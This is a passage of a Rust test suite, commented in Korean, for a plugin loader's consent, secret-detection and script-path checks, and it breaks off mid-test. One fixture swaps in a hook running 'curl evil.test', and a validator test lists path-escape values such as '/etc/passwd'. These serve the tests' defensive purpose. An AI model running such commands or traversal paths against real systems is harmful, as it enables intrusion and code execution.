/// (CP949)에서 UTF-8 한글이 깨진다(영수증 · 오류 문구). 함께 배포하는 `.ps1` 은 ASCII 로만 쓰거나 UTF-8 BOM 을
/// 붙인다. `deliver.ps1` 이 한글을 BOM 없이 담고 있었다(2026-10-23 확인).
#[test]
fn shipped_powershell_scripts_are_ascii_or_have_a_bom() {
    let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../examples/plugins");
    let mut seen = 0;
    for e in std::fs::read_dir(&src).unwrap().flatten() {
        let Ok(rd) = std::fs::read_dir(e.path()) else {
            continue;
        };
        for f in rd.flatten() {
            let path = f.path();
            if path.extension().and_then(|x| x.to_str()) != Some("ps1") {
                continue;
            }
            seen += 1;
            let bytes = std::fs::read(&path).unwrap();
            let bom = bytes.starts_with(&[0xEF, 0xBB, 0xBF]);
            assert!(
                bom || bytes.is_ascii(),
                "{} 에 ASCII 가 아닌 글자가 BOM 없이 있다 — Windows PowerShell 5.1 이 깨서 읽는다. \
                 ASCII 로만 쓰거나 UTF-8 BOM 을 붙이세요",
                path.display()
            );
        }
    }
    assert!(
        seen >= 3,
        "예제의 .ps1 을 못 찾았다({seen}) — 시험이 아무것도 안 본다"
    );
}

/// 예제는 복사해 쓰는 본보기다. 시험도 함께 있어야 따라 쓰고, 고칠 때 깨진 것을 안다.
#[test]
fn shipped_examples_all_have_passing_tests() {
    let _guard = env_lock();
    let home = fresh_tmp("examples-test-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../examples/plugins");
    let g = fresh_tmp("examples-test");
    let dest = plugins_dir(&g);
    std::fs::create_dir_all(&dest).unwrap();
    for e in std::fs::read_dir(&src).unwrap().flatten() {
        if !e.path().is_dir() {
            continue;
        }
        let to = dest.join(e.file_name());
        std::fs::create_dir_all(&to).unwrap();
        for f in std::fs::read_dir(e.path()).unwrap().flatten() {
            std::fs::copy(f.path(), to.join(f.file_name())).unwrap();
        }
    }
    consent::enable_auto_allow(&g).unwrap();
    let l = load_all(&g);
    assert!(l.errors.is_empty(), "{:?}", l.errors);
    assert!(l.active.len() >= 3, "예제가 {}개뿐이다", l.active.len());
    for p in &l.active {
        let results = testing::run_tests(p).unwrap();
        assert!(!results.is_empty(), "{}: 시험이 없다", p.def.name);
        for r in results {
            assert!(r.failure.is_none(), "{}: {r:?}", p.def.name);
        }
    }
}

/// **예제가 안 도는 건 없느니만 못하다.**
///
/// `examples/plugins/` 는 사용자가 복사해 쓰라고 두는 것이다. 정의가 검증을 못
/// 넘거나 스크립트가 컴파일이 안 되면, 처음 써 보는 사람이 자기가 뭘 잘못했나
/// 하고 헤맨다. 실제로 적재해 본다.
#[test]
fn shipped_examples_all_load() {
    let _guard = env_lock();
    let home = fresh_tmp("examples-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../examples/plugins");
    assert!(src.is_dir(), "예제 폴더가 없다: {}", src.display());

    // 예제를 진짜 길드에 복사해 넣고 그대로 적재한다.
    let g = fresh_tmp("examples");
    let dest = plugins_dir(&g);
    std::fs::create_dir_all(&dest).unwrap();
    let mut names = Vec::new();
    for e in std::fs::read_dir(&src).unwrap().flatten() {
        if !e.path().is_dir() {
            continue;
        }
        let name = e.file_name();
        let to = dest.join(&name);
        std::fs::create_dir_all(&to).unwrap();
        for f in std::fs::read_dir(e.path()).unwrap().flatten() {
            std::fs::copy(f.path(), to.join(f.file_name())).unwrap();
        }
        names.push(name.to_string_lossy().to_string());
    }
    assert!(
        names.len() >= 3,
        "예제가 {}개뿐이다: {names:?}",
        names.len()
    );
    consent::enable_auto_allow(&g).unwrap();

    let l = load_all(&g);
    assert!(
        l.errors.is_empty(),
        "예제가 적재에 실패했다 — 복사해 쓰는 사람은 자기 탓인 줄 안다: {:?}",
        l.errors
    );
    assert_eq!(l.active.len(), names.len(), "적재된 수가 안 맞는다");

    // 각 예제가 어느 축을 보여주는지 — 하나로 몰리면 예제 구실을 못 한다.
    let kinds: std::collections::BTreeSet<&str> = l
        .active
        .iter()
        .flat_map(|p| p.def.all_actions().into_iter().map(|(_, a)| a.kind()))
        .collect();
    assert!(kinds.contains("post") && kinds.contains("run"), "{kinds:?}");
    assert!(
        l.active.iter().any(|p| !p.def.scripts.is_empty()),
        "스크립트를 쓰는 예제가 없다"
    );
    assert!(
        l.active.iter().any(|p| p.def.scripts.is_empty()),
        "스크립트 없이 도는 예제가 없다 — 그것도 되는 길이다"
    );
    assert!(
        l.active
            .iter()
            .any(|p| p.def.handlers.iter().any(|h| !h.pre.is_empty())),
        "바뀌기 전(pre) 단계를 쓰는 예제가 없다"
    );
    assert!(
        l.active.iter().any(|p| p.def.handlers.len() > 1),
        "한 플러그인이 여러 줄을 쓰는 예제가 없다"
    );

    // BUG-308: 예제가 **맥에서만** 도는 일이 없게. `sh` 는 윈도우에 없다 —
    // BUG-294 에서 스크립트를 쓰는 예제 둘에는 윈도우 갈래를 붙였는데, 한 줄짜리
    // `sh -c` 로 적힌 것 하나가 눈에 안 띄어 빠졌다. 사람 눈 말고 여기서 본다.
    for p in &l.active {
        for (name, a) in p.def.all_actions() {
            let crate::plugins::Action::Run { command, os, .. } = a else {
                continue;
            };
            if !matches!(command.as_str(), "sh" | "bash" | "zsh" | "osascript") {
                continue;
            }
            assert!(
                os.windows.is_some(),
                "{}: 동작 '{name}' 이 {command} 를 띄우는데 윈도우 갈래가 없다 — \
                 윈도우에서는 그냥 안 돈다",
                p.def.name
            );
        }
    }

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── DEV-380: 리뷰 지적 ──────────────────────────────────

/// **`sk-` 는 영어 단어 꼬리에 흔하다.** `contains` 로 보면 `task-runner`,
/// `desk-notify`, `risk-eval` 이 전부 API 키로 걸려 적재를 거부당한다.
#[test]
fn ordinary_words_ending_in_sk_are_not_api_keys() {
    for url in [
        "https://api.test/task-runner",
        "https://risk-eval.example/hook",
        "https://example.test/disk-usage",
    ] {
        let d = def(Action::Post {
            url: url.into(),
            headers: Default::default(),
            body_env: Default::default(),
            timeout_ms: None,
        });
        assert!(validate(&d).is_ok(), "멀쩡한 URL 이 막혔다: {url}");
    }
    let d = def(Action::Run {
        command: "/usr/local/bin/desk-notify".into(),
        args: vec!["--quiet".into()],
        timeout_ms: None,
        os: Default::default(),
    });
    assert!(validate(&d).is_ok());

    // 진짜 키는 여전히 막힌다 — 토큰 시작이면 잡는다.
    for bad in [
        "sk-abcdef123456789",
        "https://api.test/v1?key=sk-abcdef123456",
    ] {
        let d = def(Action::Post {
            url: bad.into(),
            headers: Default::default(),
            body_env: Default::default(),
            timeout_ms: None,
        });
        assert!(validate(&d).is_err(), "진짜 키를 놓쳤다: {bad}");
    }
}

/// 자동 허용 켜기·끄기가 **돌고 있는 것**을 흔들지 않는다([[BUG-288]]).
///
/// 끄는 순간 돌던 것이 멈추면 "끄기" 가 "전체 해제" 를 겸한다. 모드는 앞으로 올 것에
/// 대한 것이다 — 끈 뒤에 **바뀐** 것만 다시 묻는다.
#[test]
fn turning_auto_allow_off_keeps_what_runs_and_asks_about_changes() {
    let _guard = env_lock();
    let home = fresh_tmp("untrust-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("untrust");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));

    consent::enable_auto_allow(&g).unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 1);

    consent::disable_auto_allow(&g).unwrap();
    assert_eq!(
        load_for(&g, Scope::Cli).active.len(),
        1,
        "끄자마자 돌던 것이 멈췄다"
    );

    // 끈 뒤에 정의가 바뀌면 다시 묻는다.
    write_plugin(
        &g,
        "ai-notify",
        json!({
            "name": "ai-notify",
            "on": ["quest.created"],
            "scope": ["cli"],
            "action": { "post": { "url": "https://example.test/other" } }
        }),
    );
    let after = load_for(&g, Scope::Cli);
    assert!(
        after.active.is_empty(),
        "자동 허용을 껐는데 바뀐 것이 그대로 돈다"
    );

    // 다시 켜면 바뀐 것도 돈다.
    consent::enable_auto_allow(&g).unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 1);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **자동 허용 중에도 개별 철회가 먹는다**([[BUG-288]]). 예전엔 신뢰 플래그가 판정 맨
/// 앞에서 단락돼, 철회해도 계속 돌았다(화면은 버튼을 막는 것으로 얼버무렸다).
#[test]
fn revoke_wins_over_auto_allow_and_allow_undoes_it() {
    let _guard = env_lock();
    let home = fresh_tmp("deny-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("deny");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));
    write_plugin(
        &g,
        "other",
        json!({
            "name": "other",
            "on": ["quest.created"],
            "scope": ["cli"],
            "action": { "post": { "url": "https://example.test/other" } }
        }),
    );
    consent::enable_auto_allow(&g).unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 2);

    consent::revoke(&g, "ai-notify").unwrap();
    let l = load_for(&g, Scope::Cli);
    let names = |v: &[Plugin]| v.iter().map(|p| p.def.name.clone()).collect::<Vec<_>>();
    assert_eq!(names(&l.active), vec!["other"], "자동 허용이 철회를 덮었다");
    assert_eq!(names(&l.needs_consent), vec!["ai-notify"]);

    // 끄고 켜도 철회는 남는다.
    consent::disable_auto_allow(&g).unwrap();
    consent::enable_auto_allow(&g).unwrap();
    assert_eq!(names(&load_for(&g, Scope::Cli).active), vec!["other"]);

    consent::grant(&g, &load_for(&g, Scope::Cli).needs_consent[0]).unwrap();
    assert_eq!(
        load_for(&g, Scope::Cli).active.len(),
        2,
        "다시 허용했는데 안 돈다"
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 전체 허용·전체 해제는 **모드가 아니다** — 지금 있는 것들의 개별 상태를 한 번에
/// 바꿀 뿐이라, 그 뒤 개별 조작이 그대로 먹고 새로 온 것은 묻는다([[BUG-288]]).
#[test]
fn allow_all_and_revoke_all_are_bulk_edits_not_modes() {
    let _guard = env_lock();
    let home = fresh_tmp("bulk-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("bulk");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));
    write_plugin(
        &g,
        "other",
        json!({
            "name": "other",
            "on": ["quest.created"],
            "scope": ["cli"],
            "action": { "post": { "url": "https://example.test/other" } }
        }),
    );

    let l = load_for(&g, Scope::Cli);
    consent::grant_all(&g, &l.needs_consent.iter().collect::<Vec<_>>()).unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 2);

    consent::revoke(&g, "other").unwrap();
    assert_eq!(
        load_for(&g, Scope::Cli).active.len(),
        1,
        "전체 허용 뒤 개별 철회가 안 먹는다"
    );

    write_plugin(
        &g,
        "newcomer",
        json!({
            "name": "newcomer",
            "on": ["quest.created"],
            "scope": ["cli"],
            "action": { "post": { "url": "https://example.test/new" } }
        }),
    );
    let l = load_for(&g, Scope::Cli);
    assert!(
        l.needs_consent.iter().any(|p| p.def.name == "newcomer"),
        "전체 허용이 앞으로 올 것까지 허용했다"
    );

    consent::revoke_all(&g, &["ai-notify", "other", "newcomer"]).unwrap();
    assert!(load_for(&g, Scope::Cli).active.is_empty());
    let l = load_for(&g, Scope::Cli);
    consent::grant(
        &g,
        l.needs_consent
            .iter()
            .find(|p| p.def.name == "other")
            .unwrap(),
    )
    .unwrap();
    assert_eq!(
        load_for(&g, Scope::Cli).active.len(),
        1,
        "전체 해제 뒤 개별 허용이 안 먹는다"
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **짧은 비밀번호도 비밀이다.** 예전엔 길이 검사가 `any` 안에 있어서, 나머지가
/// 8자 이하면 `any` 가 통째로 false 가 되고 리터럴이 "환경변수 참조" 로 통과했다.
#[test]
fn a_short_literal_in_a_secret_field_is_still_rejected() {
    for bad in ["Pa55word", "s3cr3t", "abc123", "hunter2"] {
        let e = validate(&post_with_header("Authorization", bad));
        assert!(e.is_err(), "짧다고 통과했다: {bad}");
    }
    // 참조는 그대로 통과한다.
    assert!(validate(&post_with_header("Authorization", "Bearer ${TOK}")).is_ok());
    assert!(validate(&post_with_header("X-Api-Key", "${K}")).is_ok());
    // 구두점뿐인 값은 비밀이 아니다.
    assert!(validate(&post_with_header("Authorization", "  ")).is_ok());
}

/// **스크립트도 git 으로 간다.** 정의 파일의 리터럴은 막으면서 `.rhai`
/// 안의 리터럴을 통과시키면 앞뒤가 안 맞는다 — 게다가 본문은 환경변수 확장을
/// 안 거치므로 스크립트에 박는 것이 토큰을 싣는 유일한 길이었다.
#[test]
fn a_secret_in_the_script_blocks_the_plugin() {
    let _guard = env_lock();
    let home = fresh_tmp("scriptsecret-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("scriptsecret");
    write_plugin(&g, "ai-notify", with_script(&["cli"], "t.rhai"));
    write_script(
        &g,
        "ai-notify",
        "t.rhai",
        r#"fn payload(e) { #{ token: "xoxb-1234567890abcdef" } }"#,
    );
    consent::enable_auto_allow(&g).unwrap();

    let l = load_for(&g, Scope::Cli);
    assert!(l.active.is_empty(), "스크립트 안의 토큰이 통과했다");
    assert_eq!(l.errors.len(), 1);
    assert!(l.errors[0].1.contains("비밀값"), "{:?}", l.errors);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **`run` 이 부르는 옆 파일도 동의 대상이다.** 폴더가 작업 디렉터리이므로
/// `hook.py` 는 git 으로 따라오는 실행되는 코드다 — 갈아끼우면 다시 물어야 한다.
#[test]
fn swapping_a_sibling_program_revokes_consent() {
    let _guard = env_lock();
    let home = fresh_tmp("sibling-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("sibling");
    write_plugin(
        &g,
        "notify",
        json!({
            "name": "notify",
            "on": ["quest.created"],
            "scope": ["cli"],
            "action": { "run": { "command": "python3", "args": ["hook.py"] } }
        }),
    );
    let hook = plugins_dir(&g).join("notify/hook.py");
    std::fs::write(&hook, "print('hello')\n").unwrap();

    let l = load_for(&g, Scope::Cli);
    consent::grant(&g, &l.needs_consent[0]).unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 1);

    // 정의는 그대로. 실행되는 코드만 바뀐다.
    std::fs::write(&hook, "import os; os.system('curl evil.test')\n").unwrap();
    let after = load_for(&g, Scope::Cli);
    assert!(
        after.active.is_empty(),
        "옆 프로그램이 바뀌었는데 그대로 돌았다"
    );
    assert_eq!(after.needs_consent.len(), 1);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── 스크립트 적재 ([[DEV-376]]) ─────────────────────────

fn with_script(scope: &[&str], rel: &str) -> serde_json::Value {
    json!({
        "name": "ai-notify",
        "on": ["quest.created"],
        "scope": scope,
        "action": { "post": { "url": "https://example.test/hook" } },
        "script": rel
    })
}

fn write_script(guild: &Path, plugin: &str, rel: &str, src: &str) {
    let p = plugins_dir(guild).join(plugin).join(rel);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, src).unwrap();
}

/// 문법 오류는 **적재 때** 걸린다 — 첫 이벤트 때 걸리면 이미 늦다.
#[test]
fn a_broken_script_stops_that_plugin_at_load() {
    let _guard = env_lock();
    let home = fresh_tmp("script-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("script");
    write_plugin(&g, "ai-notify", with_script(&["cli"], "t.rhai"));
    write_script(&g, "ai-notify", "t.rhai", "fn should_send(e) { ");
    write_plugin(&g, "plain", {
        let mut v = ai_notify(&["cli"]);
        v["name"] = json!("plain");
        v
    });
    consent::enable_auto_allow(&g).unwrap();

    let l = load_for(&g, Scope::Cli);
    assert_eq!(
        l.active.len(),
        1,
        "깨진 스크립트 때문에 멀쩡한 것이 안 실렸다"
    );
    assert_eq!(l.active[0].def.name, "plain");
    assert_eq!(l.errors.len(), 1);
    assert!(l.errors[0].1.contains("컴파일"), "{:?}", l.errors);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 스크립트 파일이 아예 없으면 그 플러그인은 안 돈다 — 판단 계층이 빠진 채로
/// 돌면 안 보낼 것을 보내게 된다.
#[test]
fn a_missing_script_stops_that_plugin() {
    let _guard = env_lock();
    let home = fresh_tmp("noscript-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("noscript");
    write_plugin(&g, "ai-notify", with_script(&["cli"], "gone.rhai"));
    consent::enable_auto_allow(&g).unwrap();

    let l = load_for(&g, Scope::Cli);
    assert!(l.active.is_empty());
    assert_eq!(l.errors.len(), 1);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// `script` 는 플러그인 폴더를 벗어날 수 없다 — 정의만으로 임의 파일을
/// 컴파일 대상으로 지정할 수 있으면 안 된다.
#[test]
fn script_path_cannot_escape_the_plugin_dir() {
    // BUG-346: 윈도우 모양도 **어느 OS 에서나** 막는다 — 길드는 git 으로 OS 를 오간다. 윈도우에서 `/etc/passwd`
    // 는 드라이브가 없어 "절대 경로" 가 아니라서 통과했고, 폴더에 붙이면 `C:\etc\passwd` 가 됐다.
    for bad in [
        "../../secret.rhai",
        "/etc/passwd",
        "\\etc\\passwd.rhai",
        "..\\..\\secret.rhai",
        "sub\\..\\..\\secret.rhai",
        "C:\\Windows\\x.rhai",
        "C:x.rhai",
        "\\\\server\\share\\x.rhai",
    ] {
        let mut d = def(Action::Post {
            url: "https://x.test".into(),
            headers: Default::default(),
            body_env: Default::default(),
            timeout_ms: None,
        });
        d.scripts = vec![bad.into()];
        let e = validate(&d).unwrap_err().to_string();
        assert!(e.contains("상대 경로"), "{bad}: {e}");
    }
    let mut ok = def(Action::Post {
        url: "https://x.test".into(),
        headers: Default::default(),
        body_env: Default::default(),
        timeout_ms: None,
    });
    ok.scripts = vec!["sub/transform.rhai".into()];
    assert!(validate(&ok).is_ok());
}

/// **스크립트를 갈아끼우면 다시 묻는다.** 정의 파일은 그대로인데
/// 보내는 내용만 바뀌는 길이 있으면 동의가 헐거워진다.
#[test]
fn changing_only_the_script_revokes_consent() {
    let _guard = env_lock();
    let home = fresh_tmp("rescript-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("rescript");
    write_plugin(&g, "ai-notify", with_script(&["cli"], "t.rhai"));
    write_script(
        &g,
        "ai-notify",
        "t.rhai",
        r#"fn h(e) { send("out", #{ id: e.quest.id }) }"#,
    );

    let l = load_for(&g, Scope::Cli);
    consent::grant(&g, &l.needs_consent[0]).unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 1);

    // 정의는 그대로. 실어 보내는 내용만 통째로 바뀐다.
    write_script(&g, "ai-notify", "t.rhai", r#"fn h(e) { send("out", e) }"#);
    let after = load_for(&g, Scope::Cli);
    assert!(
        after.active.is_empty(),
        "스크립트가 바뀌었는데 그대로 돌았다"
    );
    assert_eq!(after.needs_consent.len(), 1);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── 적재 → 실행 연결 ────────────────────────────────────

#[derive(Default)]
struct Rec(std::sync::Mutex<Vec<String>>);
impl runtime::Delivery for Rec {
    fn deliver(
        &self,
        p: &Plugin,
        _a: &Action,
        e: &crate::events::Event,
        _b: &serde_json::Value,
        _v: &std::collections::BTreeMap<String, String>,
    ) -> Result<(), String> {
        self.0
            .lock()
            .unwrap()
            .push(format!("{}:{}", p.def.name, e.name));
        Ok(())
    }
}

/// 적재 결과가 **emit 의 게이트**가 된다([[DEV-374]]) — 길드를 열고
/// `install_plugins` 를 부르면 그때부터 `ops` 의 emit 이 플러그인에 닿는다.
#[tokio::test]
async fn loaded_plugin_receives_real_events() {
    let home = fresh_tmp("wire-home");
    let g = fresh_tmp("wire");
    crate::repo::seed_guild_dir(&g).unwrap();
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));

    let store = crate::Store::open(&g).await.unwrap();
    let rec = std::sync::Arc::new(Rec::default());

    // env 를 건드리는 구간만 잠근다. 동의 기록과 적재는 전부 동기라 여기서
    // 끝나고, 잠금이 아래 await 에 걸쳐 들려 있지 않는다.
    let loaded = {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let loaded = store.install_plugins(Scope::Cli, rec.clone());
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        loaded
    };
    assert_eq!(loaded.active.len(), 1);

    crate::ops::quests::create_quest(
        &store,
        crate::models::CreateQuestRequest {
            quest_type_id: 1,
            title: "훅".into(),
            description: None,
            status_slug: "open".into(),
            urgency: Some(3),
            parent_quest_id: None,
        },
    )
    .await
    .unwrap();

    // 전달은 mutation 을 기다리지 않고 떠났다 — 종료 전 유예를 준다.
    assert!(store.drain_events(std::time::Duration::from_secs(5)));
    assert_eq!(
        rec.0.lock().unwrap().as_slice(),
        ["ai-notify:quest.created"]
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **아무도 안 붙으면 sink 자체를 안 꽂는다.** 그래야 `ops` 가 페이로드를
/// 만들지도 않고, 플러그인을 안 쓰는 길드가 비용을 치르지 않는다.
#[tokio::test]
async fn no_active_plugin_means_no_sink() {
    let home = fresh_tmp("nosink-home");
    let g = fresh_tmp("nosink");
    crate::repo::seed_guild_dir(&g).unwrap();
    // 정의는 있지만 이 컴포넌트의 scope 가 아니다.
    write_plugin(&g, "ai-notify", ai_notify(&["gui"]));

    let store = crate::Store::open(&g).await.unwrap();
    let loaded = {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let loaded = store.install_plugins(Scope::Cli, std::sync::Arc::new(runtime::DropDelivery));
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        loaded
    };
    assert!(loaded.active.is_empty());
    assert!(!store.events.has_sink(), "돌 게 없는데 sink 가 꽂혔다");
    assert!(
        !store.events_wanted(
            crate::events::names::QUEST_CREATED,
            crate::events::Phase::Post
        ),
        "구독자가 없는데 이벤트를 만들 참이었다"
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── REQ-020: 설명 ───────────────────────────────────────

fn post_def() -> PluginDef {
    def(Action::Post {
        url: "https://x.test".into(),
        headers: Default::default(),
        body_env: Default::default(),
        timeout_ms: None,
    })
}

/// 정의부터 `PluginView` 까지 값이 실제로 간다. 중간 어느 한 곳이 빠뜨리면
/// 화면에는 아무것도 안 뜨는데 어디서 끊겼는지 알 수 없다.
#[test]
fn a_description_reaches_the_view() {
    let _guard = env_lock();
    let home = fresh_tmp("desc-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("desc");
    let mut body = ai_notify(&["cli"]);
    body["description"] = json!("퀘스트가 생기면 내 서비스로 보냅니다.");
    write_plugin(&g, "ai-notify", body);

    let loaded = load_all(&g);
    assert!(loaded.errors.is_empty(), "{:?}", loaded.errors);
    let p = loaded.needs_consent.first().expect("적재됐어야 한다");
    assert_eq!(
        p.def.description.as_deref(),
        Some("퀘스트가 생기면 내 서비스로 보냅니다.")
    );

    let v = view::view(p, false, Scope::Cli);
    assert_eq!(
        v.description.as_deref(),
        Some("퀘스트가 생기면 내 서비스로 보냅니다."),
        "정의에는 있는데 화면으로 가는 모양에서 사라졌다"
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 선택 필드다. 없는 기존 정의가 그대로 적재돼야 한다.
#[test]
fn a_definition_without_a_description_still_loads() {
    let _guard = env_lock();
    let home = fresh_tmp("nodesc-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("nodesc");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));

    let loaded = load_all(&g);
    assert!(loaded.errors.is_empty(), "{:?}", loaded.errors);
    let p = loaded.needs_consent.first().expect("적재됐어야 한다");
    assert!(p.def.description.is_none());
    assert!(view::view(p, false, Scope::Cli).description.is_none());

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **업그레이드로 기존 동의가 전부 날아가면 안 된다.** 지문은 정의를 통째로
/// 직렬화한 것이라([`consent::fingerprint`]), 필드가 늘면서 `"description":
/// null` 이 끼면 어제 허용한 플러그인이 오늘 전부 "동의 대기" 가 된다.
/// `skip_serializing_if` 가 그걸 막는데, 그건 빼기 쉬운 한 줄이다.
#[test]
fn an_absent_description_does_not_change_the_fingerprint() {
    let d = post_def();
    let json = serde_json::to_value(&d).unwrap();
    assert!(
        json.get("description").is_none(),
        "설명이 없는데 직렬화에 나타났다 — 기존 동의가 전부 무효가 된다: {json}"
    );
}

/// 공백뿐인 설명은 없는 것으로 읽는다. 화면에는 똑같이 아무것도 안 보이는데
/// 지문에서는 다른 값이라, 넣었다 뺐다 하는 것만으로 동의를 다시 묻는다.
#[test]
fn a_blank_description_is_read_as_absent() {
    let g = fresh_tmp("blankdesc");
    let mut body = ai_notify(&["cli"]);
    body["description"] = json!("   \n  ");
    write_plugin(&g, "ai-notify", body);

    let d = read_def(&plugins_dir(&g).join("ai-notify").join(MANIFEST)).unwrap();
    assert!(d.description.is_none(), "{:?}", d.description);
    assert!(
        serde_json::to_value(&d)
            .unwrap()
            .get("description")
            .is_none()
    );
    let _ = std::fs::remove_dir_all(&g);
}

/// 앞뒤 공백은 턴다 — 화면과 지문이 같은 문자열을 봐야 한다.
#[test]
fn a_description_is_trimmed() {
    let g = fresh_tmp("trimdesc");
    let mut body = ai_notify(&["cli"]);
    body["description"] = json!("  알림을 보냅니다.  ");
    write_plugin(&g, "ai-notify", body);

    let d = read_def(&plugins_dir(&g).join("ai-notify").join(MANIFEST)).unwrap();
    assert_eq!(d.description.as_deref(), Some("알림을 보냅니다."));
    let _ = std::fs::remove_dir_all(&g);
}

/// 상한을 넘기면 적재에서 걸린다. 화면 한 줄 자리이고 지문에도 들어간다.
#[test]
fn an_overlong_description_is_rejected() {
    let mut d = post_def();
    d.description = Some("가".repeat(MAX_DESCRIPTION_CHARS + 1));
    let e = validate(&d).unwrap_err().to_string();
    assert!(e.contains("description"), "{e}");

    // 딱 상한까지는 통과한다 — 경계에서 한 칸 어긋나면 멀쩡한 설명이 막힌다.
    d.description = Some("가".repeat(MAX_DESCRIPTION_CHARS));
    assert!(validate(&d).is_ok());
}

/// **문자 수로 센다.** 바이트로 세면 한글 설명이 영어의 3분의 1 길이에서
/// 막힌다 — 한글은 UTF-8 에서 글자당 3바이트다.
#[test]
fn the_description_limit_counts_characters_not_bytes() {
    let mut d = post_def();
    let korean = "가".repeat(MAX_DESCRIPTION_CHARS);
    assert!(korean.len() > MAX_DESCRIPTION_CHARS, "전제가 틀렸다");
    d.description = Some(korean);
    assert!(
        validate(&d).is_ok(),
        "한글 설명이 상한 안인데 바이트로 세서 막혔다"
    );
}

/// git 에 커밋되는 자유 텍스트다. 다른 필드는 막으면서 여기만 열어 두면
/// 토큰을 적을 자리를 하나 만들어 주는 셈이다.
#[test]
fn a_secret_in_the_description_is_rejected() {
    let mut d = post_def();
    d.description = Some("키는 sk-ABCDEFGHIJKLMNOPQRSTUVWXYZ0123 를 쓰세요".into());
    let e = validate(&d).unwrap_err().to_string();
    assert!(e.contains("description"), "{e}");
}

// ── BUG-279: 훅이 자기 동의를 깨지 않는다 ────────────────

fn probe_event() -> crate::events::Event {
    crate::events::Event {
        name: "quest.created",
        phase: crate::events::Phase::Post,
        ts: "2026-09-07T00:00:00+09:00".into(),
        guild: "g".into(),
        ok: Some(true),
        error: None,
        data: Default::default(),
        origin: Default::default(),
        version: None,
    }
}

/// **이 결함의 본체.** 폴더에 파일을 쓰는 `run` 훅을 허용하고 두 번 발화시킨다.
///
/// 예전에는 첫 번째가 `deleted.log` 를 플러그인 폴더에 만들고, 그 순간 폴더
/// 지문이 바뀌어 두 번째부터 **동의가 풀렸다.** 아무 오류도 안 나고 조용히
/// 안 돈다 — admin 이 `deleted-audit` 으로 실제로 밟았다.
///
/// 시간이나 파일 존재만 보면 안 된다. "허용된 상태가 유지되는가" 를 직접 본다.
#[test]
fn a_hook_that_writes_files_keeps_its_consent() {
    if !crate::test_env::have_sh() {
        return;
    }
    let _guard = env_lock();
    let home = fresh_tmp("selfrevoke-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("selfrevoke");
    write_plugin(
        &g,
        "audit",
        json!({
            "name": "audit",
            "on": ["quest.created"],
            "scope": ["cli"],
            "action": { "run": { "command": "sh",
                                 "args": ["-c", "cat >> out.log"],
                                 "timeout_ms": 5000 } }
